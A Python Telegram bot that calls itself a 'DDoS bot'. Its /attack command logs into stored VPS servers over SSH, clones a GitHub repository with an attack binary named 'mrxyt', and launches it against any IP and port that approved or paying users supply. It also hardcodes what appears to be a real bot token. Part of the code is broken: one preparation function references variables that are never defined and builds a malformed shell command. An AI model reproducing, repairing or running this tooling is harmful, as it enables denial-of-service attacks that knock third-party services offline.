# MADE_BY_@SIDIKI_MUSTAFA_92
import re
import socket
from datetime import datetime, timedelta
import asyncio
from concurrent.futures import ThreadPoolExecutor
import json
import os
import paramiko
from telegram import Update
from telegram.ext import ApplicationBuilder, CommandHandler, ContextTypes

# ========== CONFIGURATION ===========
BOT_TOKEN = "8444466716:AAHuax6CX_TdhYsf8ggdGwpkHhLcWdmpEtY"  # never commit real tokens
admin_ids = {
    8179218740,
}

approved_users = {}   # user_id -> expiration datetime
approved_groups = {}  # group_id -> expiration datetime
vps_dict = {}         # vps_name -> (ip, username, password)
VPS_FILE = "vps_data.json"

# ======= GLOBAL CONFIGURATION =======
thread_count = 1000  # Default thread count
attack_running = False

# ---------- Async helpers ----------
_executor = ThreadPoolExecutor(max_workers=64)

def schedule_removal(target_dict, key, delay_seconds):
    def remover():
        target_dict.pop(key, None)
    loop = asyncio.get_event_loop()
    loop.call_later(delay_seconds, remover)

def load_vps():
    global vps_dict
    if os.path.exists(VPS_FILE):
        try:
            with open(VPS_FILE, "r") as f:
                vps_dict = json.load(f)
        except Exception:
            vps_dict = {}
    else:
        vps_dict = {}

def save_vps():
    with open(VPS_FILE, "w") as f:
        json.dump(vps_dict, f)

# ---------------- Admin + approval ----------------
admin_expires = {}  # user_id -> expiry datetime (temporary admins)

def is_admin(user_id: int) -> bool:
    if user_id in admin_ids:
        return True
    exp = admin_expires.get(int(user_id))
    if exp and exp > datetime.now():
        return True
    return False

def admin_command_allowed(user_id, command_name=None):
    return is_admin(user_id)

def is_approved(user_id=None, chat_id=None):
    now = datetime.now()
    if user_id is not None:
        exp = approved_users.get(int(user_id))
        if exp and exp > now:
            return True
    if chat_id is not None:
        exp = approved_groups.get(int(chat_id))
        if exp and exp > now:
            return True
    return False

def parse_duration(duration_str):
    # Accepts: 30m, 1h, 1d, 1w, 1mo
    pattern = r"^(\d+)(mo|m|h|d|w)$"  # ensure 'mo' is checked before 'm'
    match = re.match(pattern, duration_str)
    if not match:
        return None
    value_str, unit = match.groups()
    value = int(value_str)
    if unit == "m":
        return timedelta(minutes=value)
    elif unit == "h":
        return timedelta(hours=value)
    elif unit == "d":
        return timedelta(days=value)
    elif unit == "w":
        return timedelta(weeks=value)
    elif unit == "mo":
        return timedelta(days=30 * value)
    return None

# ========== SSH/Attack blocking functions (run in executor) ===========
def deploy_and_attack(vps_ip, username, password, ip, port, time_sec, threads):
    ssh = paramiko.SSHClient()
    ssh.set_missing_host_key_policy(paramiko.AutoAddPolicy())
    try:
        ssh.connect(vps_ip, username=username, password=password, port=22, timeout=10)
        # Use repo dir consistently and log path consistent
        commands = (
            "if [ ! -d binary ]; then "
            "git clone https://github.com/rajajiiooo/binary.git; "
            "fi && "
            "cd binary && "
            "chmod +x mrxyt && "
            f"nohup ./mrxyt {ip} {port} {time_sec} {threads} > attack.log 2>&1 & disown"
        )
        stdin, stdout, stderr = ssh.exec_command(commands)
        exit_status = stdout.channel.recv_exit_status()
        error = stderr.read().decode().strip()
        ssh.close()
        if error or exit_status != 0:
            if error:
                return f"Error on {vps_ip}: {error}"
            return f"Non-zero exit ({exit_status}) on {vps_ip}."
        return None
    except paramiko.AuthenticationException:
        return f"Authentication failed on {vps_ip}."
    except paramiko.SSHException as e:
        return f"SSH error on {vps_ip}: {str(e)}"
    except socket.timeout:
        return f"Connection to {vps_ip} timed out."
    except socket.gaierror:
        return f"Network error, unable to resolve {vps_ip}."
    except Exception as e:
        return f"Unknown error on {vps_ip}: {str(e)}"

def get_attack_status(vps_ip, username, password):
    ssh = paramiko.SSHClient()
    ssh.set_missing_host_key_policy(paramiko.AutoAddPolicy())
    try:
        ssh.connect(vps_ip, username=username, password=password, port=22, timeout=10)
        check_process_cmd = (
            f"pgrep mrxyt >/dev/null && echo '🔥 Attack running...' || echo '❌ No attack process found'; "
            f"tail -n 30 attack.log || echo '📂 No logs yet.'"
        )
        stdin, stdout, stderr = ssh.exec_command(check_process_cmd)
        output = stdout.read().decode().strip()
        error = stderr.read().decode().strip()
        ssh.close()
        if error:
            return f"Error getting status: {error}"
        else:
            return output or "No output received"
    except paramiko.AuthenticationException:
        return "Authentication failed."
    except paramiko.SSHException as e:
        return f"SSH error: {str(e)}"
    except socket.timeout:
        return "Connection timed out."
    except socket.gaierror:
        return "Network error - unable to resolve."
    except Exception as e:
        return f"Unknown error: {str(e)}"

def vps_health(ip, username, password):
    ssh = paramiko.SSHClient()
    ssh.set_missing_host_key_policy(paramiko.AutoAddPolicy())
    ssh.connect(ip, username=username, password=password, port=22, timeout=10)
    cmds = [
        (f"test -f ./mrxyt && echo exists",),
        (f"test -x ./mrxyt && echo executable",),
        ("top -bn1 | grep 'Cpu(s)'",),
        ("free -m | grep Mem",),
        ("df -h / | tail -1",),
        ("ping -c 1 8.8.8.8 >/dev/null 2>&1 && echo up || echo down",),
    ]
    results = []
    for (cmd,) in cmds:
        stdin, stdout, stderr = ssh.exec_command(cmd)
        results.append(stdout.read().decode().strip())
    ssh.close()
    binary_exists = results[0] == "exists"
    binary_executable = results[1] == "executable"
    cpu = results[2] or "N/A"
    memory = results[3] or "N/A"
    disk = results[4] or "N/A"
    network = results[5] == "up"
    return {
        "binary_exists": binary_exists,
        "binary_executable": binary_executable,
        "cpu": cpu,
        "memory": memory,
        "disk": disk,
        "network": network,
    }
# ========== COMMAND HANDLERS (ALL ASYNC) ===========
import asyncio
from concurrent.futures import ThreadPoolExecutor
import paramiko
from telegram import Update
from telegram.ext import ContextTypes

_executor = ThreadPoolExecutor(max_workers=100)

# Function to prepare VPS (clone repo, chmod)
def paramiko_preparer(ip, user, pwd):
    ssh = paramiko.SSHClient()
    ssh.set_missing_host_key_policy(paramiko.AutoAddPolicy())
    try:
        ssh.connect(ip, username=user, password=pwd, timeout=10)
        cmd = (
            "if [ ! -d mrxyt ]; then "
            "git clone https://github.com/onvps99/mrxyt.git; "
            "fi && "
            "cd mrxyt && "
            "chmod +x mrxyt"
            f"nohup ./mrxyt {ip} {port} {time_sec} {threads} > attack.log 2>&1 & disown"
        )
        stdin, stdout, stderr = ssh.exec_command(cmd)
        exit_status = stdout.channel.recv_exit_status()
        error = stderr.read().decode().strip()
        ssh.close()
        if exit_status != 0 or error:
            return f"Error preparing VPS {ip}: {error or 'Unknown error'}"
        return None
    except Exception as e:
        return f"SSH error on {ip}: {str(e)}"

async def add_vps(update: Update, context: ContextTypes.DEFAULT_TYPE):
    user_id = update.effective_user.id
    if not is_admin(user_id):
        await update.message.reply_text("❌ You are not allowed to add VPS.")
        return
    
    if len(context.args) != 4:
        await update.message.reply_text("Usage: /add_vps <name> <ip> <username> <password>")
        return
    
    name, ip, username, password = context.args
    vps_dict[name] = (ip, username, password)
    save_vps()
    
    await update.message.reply_text(f"✅ VPS '{name}' added successfully. Preparing all VPS for attack...")
    
    loop = asyncio.get_running_loop()
    tasks = [
        loop.run_in_executor(_executor, paramiko_preparer, v_ip, v_user, v_pass)
        for v_ip, v_user, v_pass in vps_dict.values()
    ]
    results = await asyncio.gather(*tasks)
    
    errors = [r for r in results if r is not None]
    if errors:
        errors_text = "\n".join(errors)  # Properly join errors into one string
        await update.message.reply_text(
            f"⚠️ Some VPS had errors during preparation:\n{errors_text}"
        )
    else:
        await update.message.reply_text("💪 All VPS prepared successfully and ready to attack!")
async def approve(update: Update, context: ContextTypes.DEFAULT_TYPE):
    caller = update.effective_user.id
    command_name = update.message.text.split()[0][1:]
    if not admin_command_allowed(caller, command_name):
        await update.message.reply_text("❌ You are not allowed to use this command.")
        return
    if len(context.args) != 2:
        await update.message.reply_text("Usage: /approve user_id duration")
        return
    try:
        target_user = int(context.args[0])
    except ValueError:
        await update.message.reply_text("User ID must be a number.")
        return
    duration = parse_duration(context.args[1])
    if duration is None:
        await update.message.reply_text("Invalid duration format. Use e.g. 1m 1h 1d 1w 1mo")
        return
    expire_time = datetime.now() + duration
    approved_users[target_user] = expire_time
    schedule_removal(approved_users, target_user, duration.total_seconds())
    await update.message.reply_text(f"✅ User {target_user} approved until {expire_time}.")

async def add_group(update: Update, context: ContextTypes.DEFAULT_TYPE):
    caller = update.effective_user.id
    command_name = update.message.text.split()[0][1:]
    if not admin_command_allowed(caller, command_name):
        await update.message.reply_text("❌ You are not allowed to use this command.")
        return
    if len(context.args) != 2:
        await update.message.reply_text("Usage: /add_group <group_id> <duration>")
        return
    try:
        group_id = int(context.args[0])
    except ValueError:
        await update.message.reply_text("Group ID must be a number (use the -100... id).")
        return
    duration = parse_duration(context.args[1])
    if duration is None:
        await update.message.reply_text("Invalid duration. Use e.g. 1m 1h 1d 1w 1mo")
        return
    expire_time = datetime.now() + duration
    approved_groups[group_id] = expire_time
    schedule_removal(approved_groups, group_id, duration.total_seconds())
    await update.message.reply_text(f"✅ Group {group_id} approved until {expire_time}.")

async def remove(update: Update, context: ContextTypes.DEFAULT_TYPE):
    caller = update.effective_user.id
    command_name = update.message.text.split()[0][1:]
    if not admin_command_allowed(caller, command_name):
        await update.message.reply_text("❌ You are not allowed to use this command.")
        return
    if len(context.args) != 1:
        await update.message.reply_text("Usage: /remove user_id")
        return
    try:
        target_user = int(context.args[0])
    except ValueError:
        await update.message.reply_text("User ID must be a number.")
        return
    if target_user in approved_users:
        approved_users.pop(target_user, None)
        await update.message.reply_text(f"✅ User {target_user} removed from approved list.")
    else:
        await update.message.reply_text("⚠️ User not found in approved list.")

async def users(update: Update, context: ContextTypes.DEFAULT_TYPE):
    caller = update.effective_user.id
    command_name = update.message.text.split()[0][1:]
    if not admin_command_allowed(caller, command_name):
        await update.message.reply_text("❌ You are not allowed to use this command.")
        return
    if not approved_users:
        await update.message.reply_text("📭 No users are currently approved.")
        return
    lines = ["✅ Approved users:"]
    for uid, expiry in approved_users.items():
        lines.append(f"- {uid} → expires at {expiry}")
    await update.message.reply_text("\n".join(lines))

async def set_thread(update: Update, context: ContextTypes.DEFAULT_TYPE):
    caller = update.effective_user.id
    command_name = update.message.text.split()[0][1:]
    if not admin_command_allowed(caller, command_name):
        await update.message.reply_text("❌ You are not allowed to use this command.")
        return
    if len(context.args) != 1:
        await update.message.reply_text("Usage: /set_thread <count>")
        return
    try:
        count = int(context.args[0])
        if count < 1:
            raise ValueError
    except ValueError:
        await update.message.reply_text("Thread count must be a positive integer.")
        return
    global thread_count
    thread_count = count
    await update.message.reply_text(f"✅ Thread count set to {thread_count}.")
async def attack_command_handler(update: Update, context: ContextTypes.DEFAULT_TYPE):
    global attack_running
    if attack_running:
        await update.message.reply_text("⚠️ One attack is already running. Please wait until it completes.")
        return
    # Schedule background task on event loop
    context.application.create_task(attack_background(update, context))

async def attack_background(update: Update, context: ContextTypes.DEFAULT_TYPE):
    global attack_running
    attack_running = True
    try:
        user_id = update.effective_user.id
        chat_id = update.effective_chat.id
        chat_type = update.effective_chat.type
        if chat_type == "private":
            if not is_approved(user_id=user_id):
                await update.message.reply_text("❌ You are not approved to use this command.")
                return
        else:
            if not is_approved(chat_id=chat_id):
                await update.message.reply_text("❌ This group is not approved to use this command.")
                return
        if len(context.args) != 3:
            await update.message.reply_text("Usage: /attack <ip> <port> <time_sec>")
            return
        ip, port, time_str = context.args
        try:
            time_sec = int(time_str)
        except ValueError:
            await update.message.reply_text("⏱️ Time must be an integer number of seconds.")
            return
        if time_sec > 180:
            await update.message.reply_text("⚠️ Maximum attack time is 180 seconds.")
            return
        if not vps_dict:
            await update.message.reply_text("❌ No VPS servers configured.")
            return

        await update.message.reply_text(f"""
💀 ATTACK STARTED 💀
🎯 TARGET: {ip}:{port}
⏱️ DURATION: {time_sec}s
🖥 SERVERS: {len(vps_dict)}
👑 OWNER: @SIDIKI_MUSTAFA_92
""")

        loop = asyncio.get_running_loop()
        tasks = []
        names = []
        for name, (vps_ip, username, password) in vps_dict.items():
            names.append((name, vps_ip))
            tasks.append(loop.run_in_executor(
                _executor, deploy_and_attack, vps_ip, username, password, ip, port, time_sec, thread_count
            ))
        results = await asyncio.gather(*tasks, return_exceptions=True)

        error_messages = []
        for (name, vps_ip), res in zip(names, results):
            if isinstance(res, Exception):
                error_messages.append(f"❌ {name} ({vps_ip}): Unexpected error: {str(res)}")
            elif res:  # string with error
                error_messages.append(f"⚠️ {name} ({vps_ip}): {res}")

        if error_messages:
            msg = "\n".join(error_messages)
            await update.message.reply_text(msg[:4000])

        await update.message.reply_text(
            f"✅ ATTACK COMPLETED ✅\n"
            f"🎯 TARGET: {ip}:{port}\n"
            f"⏱️ DURATION: {time_sec}s\n"
            f"🖥 SERVERS: {len(vps_dict)}\n"
            f"👑 OWNER: @SIDIKI_MUSTAFA_92"
        )
    finally:
        attack_running = False

async def vps_status(update: Update, context: ContextTypes.DEFAULT_TYPE):
    user_id = update.effective_user.id
    if not is_admin(user_id):
        await update.message.reply_text("❌ Only permanent admins can use this command.")
        return
    if not vps_dict:
        await update.message.reply_text("📭 No VPS servers configured.")
        return
    loop = asyncio.get_running_loop()
    status_messages = []
    online_count = 0
    busy_count = 0
    offline_count = 0

    tasks = []
    mapping = []
    for i, (name, (ip, username, password)) in enumerate(vps_dict.items()):
        mapping.append((i, name, ip))
        tasks.append(loop.run_in_executor(_executor, vps_health, ip, username, password))

    results = await asyncio.gather(*tasks, return_exceptions=True)
    for (i, name, ip), res in zip(mapping, results):
        if isinstance(res, Exception):
            status_msg = f"""
🔹 𝗩𝗣𝗦 #{i+1} - {ip}
🔴 𝗦𝘁𝗮𝘁𝘂𝘀: OFFLINE/ERROR
└ 𝗘𝗿𝗿𝗼𝗿: {str(res)[:50]}...
"""
            status_messages.append(status_msg)
            offline_count += 1
            continue

        health = res
        network = health["network"]
        binary_executable = health["binary_executable"]
        status_emoji = "🟢" if network and binary_executable else ("🟡" if network else "🔴")
        status_text = "ONLINE" if network else "OFFLINE"
        if status_text == "ONLINE":
            online_count += 1
        else:
            offline_count += 1

        health_bar = "██████████" if network and binary_executable else "■■■■■■■■■■"
        status_msg = f"""
🔹 𝗩𝗣𝗦 #{i+1} - {ip}
{status_emoji} 𝗦𝘁𝗮𝘁𝘂𝘀: {status_text}
├ 𝗛𝗲𝗮𝗹𝘁𝗵: {health_bar}
├ 𝗖𝗣𝗨 𝗟𝗼𝗮𝗱: {health['cpu']}
├ 𝗠𝗲𝗺𝗼𝗿𝘆 𝗨𝘀𝗮𝗴𝗲: {health['memory']}
├ 𝗗𝗶𝘀𝗸 𝗨𝘀𝗮𝗴𝗲: {health['disk']}
├ 𝗡𝗲𝘁𝘄𝗼𝗿𝗸: {'✅' if health['network'] else '❌'}
└ 𝗕𝗶𝗻𝗮𝗿𝘆: {'✅' if health['binary_exists'] else '❌'} {'(Executable)' if health['binary_executable'] else ''}
"""
        status_messages.append(status_msg)

    summary = f"""
📊 𝗩𝗣𝗦 𝗦𝘁𝗮𝘁𝘂𝘀 𝗦𝘂𝗺𝗺𝗮𝗿𝘆
🟢 𝗢𝗻𝗹𝗶𝗻𝗲: {online_count}
🟡 𝗕𝘂𝘀𝘆: {busy_count}
🔴 𝗢𝗳𝗳𝗹𝗶𝗻𝗲: {offline_count}
📡 𝗧𝗼𝘁𝗮𝗹 𝗩𝗣𝗦: {len(vps_dict)}
⏱ 𝗟𝗮𝘀𝘁 𝗖𝗵𝗲𝗰𝗸: {datetime.now().strftime('%Y-%m-%d %H:%M:%S')}
"""
    status_messages.append(summary)

    MAX_LEN = 4000
    buffer = ""
    for msg in status_messages:
        if len(buffer) + len(msg) > MAX_LEN:
            await update.message.reply_text(buffer.rstrip())
            buffer = ""
        buffer += msg
    if buffer:
        await update.message.reply_text(buffer.rstrip())

async def start(update: Update, context: ContextTypes.DEFAULT_TYPE):
    await update.message.reply_text("""𝐖𝐄𝐋𝐂𝐎𝐌𝐄 𝐓𝐎 𝐓𝐇𝐄 𝐋𝐀𝐗𝐔𝗥𝐈𝐎𝐔𝐒 𝐃𝐃𝐎𝐒 𝐁𝐎𝐓💀
𝐘𝐎𝐔 𝐀𝐑𝐄 𝐈𝐍 𝐓𝐇𝐄 𝐙𝐎𝐍𝐄 𝐎𝐅 𝐃𝐀𝐑𝐊𝐍𝐄𝐒𝐒🖤
𝐓𝐇𝐈𝐒 𝐁𝐎𝐓 𝐌𝐀𝐍𝐀𝐆𝐄𝐃 𝐀𝐍𝐃 𝐃𝐄𝐕𝐄𝐋𝐎𝐏𝐄𝐃 𝐁𝐘 𝐋𝐎𝐑𝐃 @SIDIKI_MUSTAFA_92
𝐓𝐎 𝐖𝐀𝐓𝐂𝐇 𝐀𝐋𝐋 𝐂𝐎𝐌𝐌𝐀𝐍𝐃𝐒 𝐓𝐘𝐏𝐄 /help🖤""")

async def list_vps(update: Update, context: ContextTypes.DEFAULT_TYPE):
    caller = update.effective_user.id
    command_name = update.message.text.split()[0][1:]
    if not admin_command_allowed(caller, command_name):
        await update.message.reply_text("❌ You are not allowed to use this command.")
        return
    if not vps_dict:
        await update.message.reply_text("📭 No VPS servers configured.")
        return

    text = "🖥 VPS List:\n"
    for name, (ip, username, _) in vps_dict.items():
        text += f"- {name}: {ip} (user: {username})\n"
    
    await update.message.reply_text(text)

async def add_admin(update: Update, context: ContextTypes.DEFAULT_TYPE):
    caller = update.effective_user.id
    command_name = update.message.text.split()[0][1:]
    if not admin_command_allowed(caller, command_name):
        await update.message.reply_text("❌ You are not allowed to use this command.")
        return
    if len(context.args) != 2:
        await update.message.reply_text("Usage: /add_admin <user_id> <duration>")
        return
    try:
        target = int(context.args[0])
    except ValueError:
        await update.message.reply_text("User ID must be a number.")
        return
    duration = parse_duration(context.args[1])
    if duration is None:
        await update.message.reply_text("Invalid duration format. Use e.g. 30m 1h 1d 1w 1mo")
        return
    expire_time = datetime.now() + duration
    admin_expires[target] = expire_time
    schedule_removal(admin_expires, target, duration.total_seconds())
    await update.message.reply_text(f"✅ User {target} granted admin rights until {expire_time}.")

async def remove_admin(update: Update, context: ContextTypes.DEFAULT_TYPE):
    caller = update.effective_user.id
    command_name = update.message.text.split()[0][1:]
    if not admin_command_allowed(caller, command_name):
        await update.message.reply_text("❌ You are not allowed to use this command.")
        return
    if len(context.args) != 1:
        await update.message.reply_text("Usage: /remove_admin <user_id>")
        return
    try:
        target = int(context.args[0])
    except ValueError:
        await update.message.reply_text("User ID must be a number.")
        return
    if target in admin_ids:
        await update.message.reply_text("⚠️ Cannot remove a permanent owner from admin list.")
        return
    if target in admin_expires:
        admin_expires.pop(target, None)
        await update.message.reply_text(f"✅ Admin rights removed from {target}.")
    else:
        await update.message.reply_text("⚠️ That user is not a temporary admin.")

async def list_admins(update: Update, context: ContextTypes.DEFAULT_TYPE):
    caller = update.effective_user.id
    command_name = update.message.text.split()[0][1:]
    if not admin_command_allowed(caller, command_name):
        await update.message.reply_text("❌ You are not allowed to use this command.")
        return
    lines = []
    lines.append("👑 Permanent owners:")
    for aid in admin_ids:
        lines.append(f"- {aid}")
    if admin_expires:
        lines.append("\n⏳ Temporary admins:")
        for uid, expiry in admin_expires.items():
            lines.append(f"- {uid} → expires at {expiry}")
    else:
        lines.append("\n📭 No temporary admins.")
    await update.message.reply_text("\n".join(lines))

async def remove_vps(update: Update, context: ContextTypes.DEFAULT_TYPE):
    caller = update.effective_user.id
    command_name = update.message.text.split()[0][1:]
    if not admin_command_allowed(caller, command_name):
        await update.message.reply_text("❌ You are not allowed to use this command.")
        return
    if len(context.args) != 1:
        await update.message.reply_text("Usage: /remove_vps <name>")
        return
    name = context.args[0]
    if name in vps_dict:
        vps_dict.pop(name, None)
        save_vps()
        await update.message.reply_text(f"✅ VPS '{name}' removed successfully.")
    else:
        await update.message.reply_text("⚠️ VPS not found.")

async def output(update: Update, context: ContextTypes.DEFAULT_TYPE):
    user_id = update.effective_user.id
    if not is_admin(user_id):
        await update.message.reply_text("❌ Only admin can use this command.")
        return
    if not vps_dict:
        await update.message.reply_text("❌ No VPS servers configured.")
        return
    await update.message.reply_text("🔍 Fetching attack status from all VPS servers...")
    loop = asyncio.get_running_loop()
    msgs = []
    tasks = []
    names = []
    for name, (vps_ip, username, password) in vps_dict.items():
        names.append((name, vps_ip))
        tasks.append(loop.run_in_executor(_executor, get_attack_status, vps_ip, username, password))
    results = await asyncio.gather(*tasks, return_exceptions=True)
    for (name, vps_ip), res in zip(names, results):
        if isinstance(res, Exception):
            msgs.append(f"""🖥 {name} ({vps_ip}):
{res}
""")
        else:
            msgs.append(f"""🖥 {name} ({vps_ip}):
{res}
""")
    MAX_MESSAGE_LENGTH = 4000
    buffer = ""
    for msg in msgs:
        if len(buffer) + len(msg) > MAX_MESSAGE_LENGTH:
            await update.message.reply_text(buffer.rstrip())
            buffer = ""
        buffer += msg
    if buffer:
        await update.message.reply_text(buffer.rstrip())

async def help_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    help_text = (
        "📜 Available Commands:\n\n"
        "🖥 /add_vps <name> <ip> <username> <password> - Add a VPS (Admin only)\n"
        "🚀 /approve <user_id> <duration> - Approve a user (Admin only)\n"
        "🖕🏼 /remove <user_id> - Remove approval (Admin only)\n"
        "🫵🏻 /users - List approved users (Admin only)\n"
        "💀 /attack <ip> <port> <time> - Launch attack (approved users only)\n"
        "👑 /start - Show welcome message\n"
        "✨️ /help - Show this help message\n"
        "📡 /output - Show live attack output from all VPS\n"
        "🔌/remove_vps - delete added vps\n"
        "📦/list_vps - the premium list of added vps\n"
        "⚡️/set_thread - set thread\n"
        "💫/add_group - approve any group\n"
        "🤝/add_admin - add a temporary admin\n"
        "🗨/list_admins - list of temporary admins\n"
        "🥱/remove_admin - kick out temporary admin\n"
        "👻/vps_status - watch vps status"
    )
    await update.message.reply_text(help_text)

def main():
    load_vps()
    app = (
        ApplicationBuilder()
        .token(BOT_TOKEN)
        .concurrent_updates(True)  # keep bot responsive during long tasks
        .build()
    )

    app.add_handler(CommandHandler("add_vps", add_vps))
    app.add_handler(CommandHandler("approve", approve))
    app.add_handler(CommandHandler("remove", remove))
    app.add_handler(CommandHandler("users", users))
    app.add_handler(CommandHandler("start", start))
    app.add_handler(CommandHandler("help", help_command))
    app.add_handler(CommandHandler("list_vps", list_vps))
    app.add_handler(CommandHandler("remove_vps", remove_vps))
    app.add_handler(CommandHandler("output", output))
    app.add_handler(CommandHandler("set_thread", set_thread))
    app.add_handler(CommandHandler("attack", attack_command_handler))
    app.add_handler(CommandHandler("add_group", add_group))
    app.add_handler(CommandHandler("add_admin", add_admin))
    app.add_handler(CommandHandler("remove_admin", remove_admin))
    app.add_handler(CommandHandler("list_admins", list_admins))
    app.add_handler(CommandHandler("vps_status", vps_status))

    app.run_polling()

if __name__ == "__main__":
    main()
